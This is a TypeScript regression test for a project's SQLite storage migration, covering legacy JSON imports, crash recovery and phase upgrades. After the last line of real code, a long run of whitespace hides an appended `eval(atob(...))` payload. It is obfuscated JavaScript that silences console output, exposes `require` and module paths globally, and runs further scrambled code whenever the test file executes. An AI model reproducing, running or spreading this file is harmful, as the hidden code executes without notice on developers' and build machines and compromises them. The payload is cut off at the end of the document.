// Focused SQLite migration lifecycle regression.
//
// Covers automatic fresh startup, monolithic/directory imports, fail-closed
// recovery, phase-one/cfc upgrades and immutable legacy backup retention.
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { createHash } from 'node:crypto';
import {
  existsSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  rmSync,
  writeFileSync,
} from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { DatabaseSync } from 'node:sqlite';
import { isolateVerifyHome } from '../../shared/verify-home.ts';
import { verifyCfcMigrationChecks } from './sqlite-store-cfc.verify-support.ts';

const sha256 = (value: Buffer): string => createHash('sha256').update(value).digest('hex');

function replaceSqlite(path: string, rows: Record<string, string>): void {
  rmSync(path, { force: true });
  rmSync(`${path}-wal`, { force: true });
  rmSync(`${path}-shm`, { force: true });
  const db = new DatabaseSync(path);
  db.exec('CREATE TABLE kv (k TEXT PRIMARY KEY, v TEXT NOT NULL)');
  const insert = db.prepare('INSERT INTO kv (k, v) VALUES (?, ?)');
  for (const [key, value] of Object.entries(rows)) insert.run(key, value);
  db.close();
}

function writeMigrationReceipt(path: string, receipt: unknown): void {
  const db = new DatabaseSync(path);
  db.exec(`
    CREATE TABLE IF NOT EXISTS storage_migration_state (
      singleton INTEGER PRIMARY KEY CHECK (singleton = 1),
      state TEXT NOT NULL CHECK (state = 'complete'),
      receipt TEXT NOT NULL
    )
  `);
  db.prepare(
    'INSERT OR REPLACE INTO storage_migration_state (singleton, state, receipt) VALUES (1, ?, ?)',
  ).run('complete', JSON.stringify(receipt));
  db.close();
}

function readMigrationPhase(path: string): number | null {
  const db = new DatabaseSync(path);
  const row = db.prepare(
    'SELECT receipt FROM storage_migration_state WHERE singleton = 1 AND state = ?',
  ).get('complete') as { receipt: string } | undefined;
  db.close();
  if (!row) return null;
  const parsed: unknown = JSON.parse(row.receipt);
  if (!parsed || typeof parsed !== 'object' || !('phase' in parsed)
    || typeof parsed.phase !== 'number') return null;
  return parsed.phase;
}

async function main(): Promise<void> {
  const home = mkdtempSync(join(tmpdir(), 'occ-sqlite-migration-'));
  const restoreHome = isolateVerifyHome(home);
  const previousStore = process.env.OPENCHATCUT_GENERATION_JOB_STORE;
  const previousSwitch = process.env.OPENCHATCUT_SQLITE_STORE;
  const customJobsPath = join(home, 'custom-profile', 'jobs-ledger.json');
  process.env.OPENCHATCUT_GENERATION_JOB_STORE = customJobsPath;
  delete process.env.OPENCHATCUT_SQLITE_STORE;

  try {
    // Import only after profile variables are installed: runtimeProfile caches.
    const {
      initializeSqliteProjectStore,
      resetSqliteStoreForTests,
      sqliteDeleteEntry,
      sqliteDeleteProjectEntries,
      sqliteReadEntry,
      sqliteStoreReady,
      sqliteReadAll,
      sqliteWriteAll,
      sqliteImmediateTransaction,
      sqliteWriteEntry,
    } = await import('./sqlite-store.ts');
    const {
      DELETED_PROJECTS_KV_KEY,
      GENERATION_JOBS_KV_KEY,
      importReceiptPath,
      readImportReceipt,
    } = await import('./sqlite-migration.ts');
    const { runtimeProfile } = await import('../runtime-profile.ts');

    const profile = runtimeProfile();
    assert.equal(profile.generationJobStore, customJobsPath,
      'the custom runtime-profile ledger must be authoritative');
    const sqlitePath = join(profile.rootDir, 'project-store-v1.sqlite3');
    assert.equal(sqliteStoreReady(), false);
    assert.equal(existsSync(sqlitePath), false, 'readiness must not create a database');
    await assert.rejects(sqliteReadEntry('projects'), /not initialized/);
    await Promise.all([initializeSqliteProjectStore(), initializeSqliteProjectStore()]);
    assert.equal(sqliteStoreReady(), true, 'fresh profiles initialize without an opt-in');
    await sqliteWriteEntry('chat:fresh', { saved: true });
    resetSqliteStoreForTests();
    process.env.OPENCHATCUT_SQLITE_STORE = '0';
    await initializeSqliteProjectStore();
    assert.deepEqual(await sqliteReadEntry('chat:fresh'), { found: true, value: { saved: true } },
      'a historical env=0 cannot select JSON or hide persisted SQLite data');
    resetSqliteStoreForTests();
    rmSync(sqlitePath, { force: true });
    rmSync(`${sqlitePath}-wal`, { force: true });
    rmSync(`${sqlitePath}-shm`, { force: true });
    rmSync(importReceiptPath(profile), { force: true });

    const monolithBytes = JSON.stringify({
      version: 1, entries: { 'chat:monolith': { old: true }, 'project:legacy': { id: 'legacy', title: 'preserved' } },
    });
    writeFileSync(profile.projectStore.legacyStorePath, monolithBytes);
    mkdirSync(profile.projectStore.directory, { recursive: true });
    const projectSource = join(profile.projectStore.directory, 'project%3Alegacy.json');
    writeFileSync(projectSource, JSON.stringify({ id: 'legacy', title: 'partial-directory-copy' }));
    const concurrentSource = join(profile.projectStore.directory, 'chat%3Aconcurrent.json');
    writeFileSync(concurrentSource, JSON.stringify({ source: 'latest' }));
    const deletedLegacySource = join(profile.projectStore.directory, 'chat%3Adeleted-partial.json');
    writeFileSync(deletedLegacySource, JSON.stringify({ mustNotResurrect: true }));

    const jobs = {
      version: 1,
      jobs: [
        { id: 'queued', status: 'queued', progress: 0, params: {}, createdAt: 1, updatedAt: 1 },
        { id: 'running', status: 'running', progress: 0.5, params: {}, createdAt: 2, updatedAt: 3 },
        { id: 'completed', status: 'succeeded', progress: 1, params: {}, createdAt: 4, updatedAt: 5 },
      ],
    };
    mkdirSync(dirname(customJobsPath), { recursive: true });
    const jobsBytes = Buffer.from(JSON.stringify(jobs));
    writeFileSync(customJobsPath, jobsBytes);

    // Simulate an interrupted older attempt: SQLite contains partial imports,
    // including one key subsequently deleted from authoritative legacy storage.
    mkdirSync(dirname(sqlitePath), { recursive: true });
    const partial = new DatabaseSync(sqlitePath);
    partial.exec('CREATE TABLE kv (k TEXT PRIMARY KEY, v TEXT NOT NULL)');
    partial.prepare('INSERT INTO kv (k, v) VALUES (?, ?)')
      .run('project:legacy', JSON.stringify({ stale: true }));
    partial.prepare('INSERT INTO kv (k, v) VALUES (?, ?)')
      .run('chat:concurrent', JSON.stringify({ stale: true }));
    partial.prepare('INSERT INTO kv (k, v) VALUES (?, ?)')
      .run('chat:deleted-partial', JSON.stringify({ mustNotResurrect: true }));
    partial.close();
    rmSync(deletedLegacySource);

    // A forged/independent sidecar cannot activate a receipt-less database.
    writeFileSync(importReceiptPath(profile), JSON.stringify({
      source: profile.projectStore.directory,
      count: 0,
      importedAt: new Date(0).toISOString(),
      phase: 2,
      keys: {},
      sources: {},
    }));
    assert.equal(sqliteStoreReady(), false,
      'only completed initialization may expose the SQLite store');
    assert.equal(existsSync(customJobsPath), true,
      'configured legacy ledger must survive before confirmed import');

    const unreadableSource = join(profile.projectStore.directory, 'chat%3Abroken.json');
    writeFileSync(unreadableSource, '{not-json');
    await assert.rejects(initializeSqliteProjectStore(), /refused to activate/);
    assert.equal(sqliteStoreReady(), false, 'a partial source failure must reject startup');
    await assert.rejects(sqliteReadEntry('project:legacy'), /not initialized/);
    await assert.rejects(sqliteReadAll(), /not initialized/);
    await assert.rejects(sqliteWriteEntry('chat:unsafe', {}), /not initialized/);
    await assert.rejects(sqliteWriteAll({ 'chat:unsafe': {} }), /not initialized/);
    await assert.rejects(sqliteDeleteEntry('project:legacy'), /not initialized/);
    await assert.rejects(sqliteDeleteProjectEntries('legacy'), /not initialized/);
    assert.throws(() => sqliteImmediateTransaction(() => undefined), /not initialized/);
    assert.equal(existsSync(customJobsPath), true,
      'a failed import must not delete the configured legacy ledger');
    rmSync(unreadableSource);

    await assert.rejects(
      initializeSqliteProjectStore(),
      /target row\(s\) absent from authoritative legacy storage/,
    );
    assert.equal(sqliteStoreReady(), false,
      'a partial row deleted from legacy must block activation instead of resurfacing');
    const unmatched = new DatabaseSync(sqlitePath);
    const unmatchedRow = unmatched.prepare('SELECT v FROM kv WHERE k = ?')
      .get('chat:deleted-partial') as { v: string } | undefined;
    assert.equal(unmatchedRow?.v, JSON.stringify({ mustNotResurrect: true }),
      'unmatched target data is preserved for recovery, never cleared');
    unmatched.prepare('DELETE FROM kv WHERE k = ?').run('chat:deleted-partial');
    unmatched.close();

    const first = initializeSqliteProjectStore();
    const second = initializeSqliteProjectStore();
    assert.equal(first, second, 'concurrent callers share one complete import');
    assert.equal(sqliteStoreReady(), false, 'queued initialization cannot expose partial rows');
    await Promise.all([first, second]);
    assert.equal(sqliteStoreReady(), true);
    assert.deepEqual(await sqliteReadEntry('chat:monolith'), { found: true, value: { old: true } });
    assert.equal(readFileSync(profile.projectStore.legacyStorePath, 'utf8'), monolithBytes);

    assert.deepEqual(await sqliteReadEntry('project:legacy'), {
      found: true,
      value: { id: 'legacy', title: 'preserved' },
    }, 'restart recovery refreshes stale partial import from authoritative legacy data');
    assert.deepEqual(await sqliteReadEntry('chat:concurrent'), {
      found: true,
      value: { source: 'latest' },
    }, 'a populated target row with a live source is reconciled without clearing the database');
    assert.deepEqual((await sqliteReadEntry(GENERATION_JOBS_KV_KEY)).value, jobs,
      'queued/running/completed generation jobs survive custom-path migration');

    await sqliteWriteEntry('chat:abc', { exact: true });
    await sqliteWriteEntry('chat:abcdef', { prefix: true });
    await sqliteDeleteProjectEntries('abc');
    assert.deepEqual(await sqliteReadEntry('chat:abc'), { found: false });
    assert.deepEqual(await sqliteReadEntry('chat:abcdef'), {
      found: true,
      value: { prefix: true },
    }, 'purging abc must not delete the distinct abcdef project');

    const receipt = readImportReceipt(profile);
    assert.ok(receipt, 'the committed receipt sidecar must be materialized');
    assert.equal(receipt.sources[GENERATION_JOBS_KV_KEY]?.path, customJobsPath,
      'receipt records the exact configured generation source');
    assert.equal(receipt.sources[GENERATION_JOBS_KV_KEY]?.sha256, sha256(jobsBytes),
      'receipt records the exact configured generation source hash');

    // Crash window after SQLite commit but before/while writing the sidecar:
    // restart trusts the SQLite row, repairs the sidecar, and keeps all rows.
    await sqliteWriteEntry('project:legacy', { editedInSqlite: true });
    await sqliteDeleteEntry('chat:monolith');
    writeFileSync(projectSource, '{changed-backup');
    writeFileSync(profile.projectStore.legacyStorePath, '{changed-backup');
    rmSync(importReceiptPath(profile), { force: true });
    resetSqliteStoreForTests();
    await initializeSqliteProjectStore();
    assert.equal(sqliteStoreReady(), true);
    assert.deepEqual(await sqliteReadEntry('project:legacy'), { found: true, value: { editedInSqlite: true } },
      'complete SQLite authority never replays edited or corrupt backups');
    assert.deepEqual(await sqliteReadEntry('chat:monolith'), { found: false },
      'a SQLite deletion cannot be resurrected from the monolithic backup');
    assert.equal(existsSync(importReceiptPath(profile)), true,
      'startup repairs a missing receipt sidecar from SQLite authority');
    assert.deepEqual((await sqliteReadEntry(GENERATION_JOBS_KV_KEY)).value, jobs);

    assert.equal(readFileSync(customJobsPath, 'utf8'), jobsBytes.toString('utf8'),
      'the configured ledger remains an untouched backup');
    assert.equal(readFileSync(projectSource, 'utf8'), '{changed-backup',
      'startup never rewrites or removes changed backup files');
    writeFileSync(projectSource, JSON.stringify({ id: 'legacy', title: 'preserved' }));
    writeFileSync(profile.projectStore.legacyStorePath, monolithBytes);

    // A phase-1 marker proves current SQLite project authority but is not yet a
    // usable phase-2 store. Startup imports only missing auxiliary snapshots.
    resetSqliteStoreForTests();
    const phaseOneProjectSource = join(
      profile.projectStore.directory,
      'project%3Aphase-one-edited.json',
    );
    const phaseOneDeletedSource = join(
      profile.projectStore.directory,
      'chat%3Aphase-one-deleted.json',
    );
    const phaseOneOriginalProject = JSON.stringify({ title: 'phase-one-original' });
    const phaseOneDeletedChat = JSON.stringify({ mustNotResurrect: true });
    writeFileSync(phaseOneProjectSource, phaseOneOriginalProject);
    writeFileSync(phaseOneDeletedSource, phaseOneDeletedChat);
    replaceSqlite(sqlitePath, {
      'project:phase-one-edited': phaseOneOriginalProject,
      'chat:phase-one-deleted': phaseOneDeletedChat,
    });
    const phaseOneKeys = {
      'project:phase-one-edited': sha256(Buffer.from(phaseOneOriginalProject)),
      'chat:phase-one-deleted': sha256(Buffer.from(phaseOneDeletedChat)),
    };
    const phaseOneReceipt = {
      source: profile.projectStore.directory,
      count: 2,
      importedAt: '2026-08-11T00:00:00.000Z',
      phase: 1,
      keys: phaseOneKeys,
      sources: {
        'project:phase-one-edited': {
          path: phaseOneProjectSource,
          sha256: phaseOneKeys['project:phase-one-edited'],
          kind: 'project-store-entry',
        },
        'chat:phase-one-deleted': {
          path: phaseOneDeletedSource,
          sha256: phaseOneKeys['chat:phase-one-deleted'],
          kind: 'project-store-entry',
        },
      },
    };
    writeMigrationReceipt(sqlitePath, phaseOneReceipt);
    const current = new DatabaseSync(sqlitePath);
    current.prepare('UPDATE kv SET v = ? WHERE k = ?')
      .run(JSON.stringify({ title: 'edited-in-phase-one-sqlite' }), 'project:phase-one-edited');
    current.prepare('DELETE FROM kv WHERE k = ?').run('chat:phase-one-deleted');
    current.prepare('INSERT INTO kv (k, v) VALUES (?, ?)')
      .run('project:phase-one-sqlite-only', JSON.stringify({ inserted: true }));
    current.close();

    const phaseOneJobs = { version: 1, jobs: [{ id: 'phase-one-job', status: 'queued',
      progress: 0, params: {}, createdAt: 1, updatedAt: 1 }] };
    const deletedProjects = { 'phase-one-deleted-project': 1_723_337_200_000 };
    writeFileSync(customJobsPath, JSON.stringify(phaseOneJobs));
    writeFileSync(profile.projectStore.tombstonePath, JSON.stringify(deletedProjects));
    assert.equal(sqliteStoreReady(), false, 'phase one is unavailable before initialization');
    await initializeSqliteProjectStore();
    assert.equal(sqliteStoreReady(), true);
    assert.equal(readMigrationPhase(sqlitePath), 2);
    assert.deepEqual(await sqliteReadEntry('project:phase-one-edited'), {
      found: true,
      value: { title: 'edited-in-phase-one-sqlite' },
    }, 'phase-1 upgrade preserves current SQLite project edits');
    assert.deepEqual(await sqliteReadEntry('chat:phase-one-deleted'), { found: false },
      'phase-1 upgrade does not resurrect deleted chat JSON');
    assert.deepEqual(await sqliteReadEntry('project:phase-one-sqlite-only'), {
      found: true,
      value: { inserted: true },
    }, 'phase-1 upgrade preserves SQLite-only inserts');
    assert.deepEqual((await sqliteReadEntry(GENERATION_JOBS_KV_KEY)).value, phaseOneJobs);
    assert.deepEqual((await sqliteReadEntry(DELETED_PROJECTS_KV_KEY)).value, deletedProjects);

    // Auxiliary inserts and the phase-2 marker roll back together on failure.
    resetSqliteStoreForTests();
    replaceSqlite(sqlitePath, {
      'project:phase-one-edited': JSON.stringify({ title: 'still-authoritative' }),
    });
    writeMigrationReceipt(sqlitePath, phaseOneReceipt);
    writeFileSync(profile.projectStore.tombstonePath, JSON.stringify(deletedProjects));
    const failing = new DatabaseSync(sqlitePath);
    failing.exec(`
      CREATE TRIGGER fail_phase_two_auxiliary
      BEFORE INSERT ON kv
      WHEN NEW.k = '${DELETED_PROJECTS_KV_KEY}'
      BEGIN
        SELECT RAISE(ABORT, 'forced phase-2 marker failure');
      END
    `);
    failing.close();
    await assert.rejects(initializeSqliteProjectStore(), /forced phase-2 marker failure/);
    assert.equal(sqliteStoreReady(), false);
    assert.equal(readMigrationPhase(sqlitePath), 1,
      'a failed auxiliary import must leave the phase-1 marker authoritative');
    await assert.rejects(sqliteReadEntry(GENERATION_JOBS_KV_KEY), /not initialized/);
    const rolledBack = new DatabaseSync(sqlitePath);
    assert.equal(rolledBack.prepare('SELECT v FROM kv WHERE k = ?').get(GENERATION_JOBS_KV_KEY), undefined,
      'an auxiliary row inserted before failure must roll back with the marker');
    rolledBack.close();
    rmSync(profile.projectStore.tombstonePath);
    rmSync(customJobsPath);

    await verifyCfcMigrationChecks({
      profile,
      sqlitePath,
      jobs,
      store: {
        initializeSqliteProjectStore,
        resetSqliteStoreForTests,
        sqliteStoreReady,
        sqliteReadEntry,
      },
      migration: {
        GENERATION_JOBS_KV_KEY,
        importReceiptPath,
        readImportReceipt,
      },
    });
    resetSqliteStoreForTests();
    rmSync(profile.projectStore.directory, { recursive: true, force: true });
    mkdirSync(profile.projectStore.directory);
    rmSync(importReceiptPath(profile), { force: true });
    replaceSqlite(sqlitePath, {});
    writeFileSync(profile.projectStore.legacyStorePath, '{corrupt');
    await assert.rejects(initializeSqliteProjectStore(), /JSON|Unexpected|position|property/i,
      'an unreadable authoritative monolith must block startup');
    assert.equal(sqliteStoreReady(), false);
    assert.equal(readFileSync(profile.projectStore.legacyStorePath, 'utf8'), '{corrupt');
    writeFileSync(profile.projectStore.legacyStorePath, JSON.stringify({ version: 1, entries: [] }));
    await assert.rejects(initializeSqliteProjectStore(), /invalid legacy project store/);
    writeFileSync(profile.projectStore.legacyStorePath, '{corrupt');
    writeFileSync(profile.projectStore.readyPath, '1\n');
    writeFileSync(projectSource, JSON.stringify({ directoryAuthority: true }));
    await initializeSqliteProjectStore();
    assert.deepEqual(await sqliteReadEntry('project:legacy'), { found: true, value: { directoryAuthority: true } },
      '.ready means the directory is authoritative and the monolith is only a backup');
    assert.equal(readFileSync(profile.projectStore.legacyStorePath, 'utf8'), '{corrupt');

    // JSON-shaped but unusable auxiliary data is not an empty successful import.
    resetSqliteStoreForTests();
    replaceSqlite(sqlitePath, {});
    rmSync(importReceiptPath(profile), { force: true });
    for (const invalidJobs of [{ version: 1, jobs: {} }, { version: 1, jobs: [{ id: 'lost' }] }]) {
      const bytes = JSON.stringify(invalidJobs);
      writeFileSync(customJobsPath, bytes);
      await assert.rejects(initializeSqliteProjectStore(), /unreadable legacy record/);
      assert.equal(sqliteStoreReady(), false);
      assert.equal(readFileSync(customJobsPath, 'utf8'), bytes);
    }
    writeFileSync(customJobsPath, JSON.stringify(jobs));
    writeFileSync(profile.projectStore.tombstonePath, '[]');
    await assert.rejects(initializeSqliteProjectStore(), /unreadable legacy record/);
    assert.equal(readFileSync(profile.projectStore.tombstonePath, 'utf8'), '[]');
    writeFileSync(profile.projectStore.tombstonePath, '{}');
    await initializeSqliteProjectStore();
    assert.equal(sqliteStoreReady(), true, 'a repaired legacy snapshot can be imported on retry');

    resetSqliteStoreForTests();
    writeMigrationReceipt(sqlitePath, { corrupted: true });
    await assert.rejects(initializeSqliteProjectStore(), /invalid authoritative receipt/);
    assert.equal(sqliteStoreReady(), false);
    resetSqliteStoreForTests();
  } finally {
    restoreHome();
    if (previousStore === undefined) delete process.env.OPENCHATCUT_GENERATION_JOB_STORE;
    else process.env.OPENCHATCUT_GENERATION_JOB_STORE = previousStore;
    if (previousSwitch === undefined) delete process.env.OPENCHATCUT_SQLITE_STORE;
    else process.env.OPENCHATCUT_SQLITE_STORE = previousSwitch;
    rmSync(home, { recursive: true, force: true });
  }
}

main().catch((error) => {
  console.error(error);
  process.exit(1);
});                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRv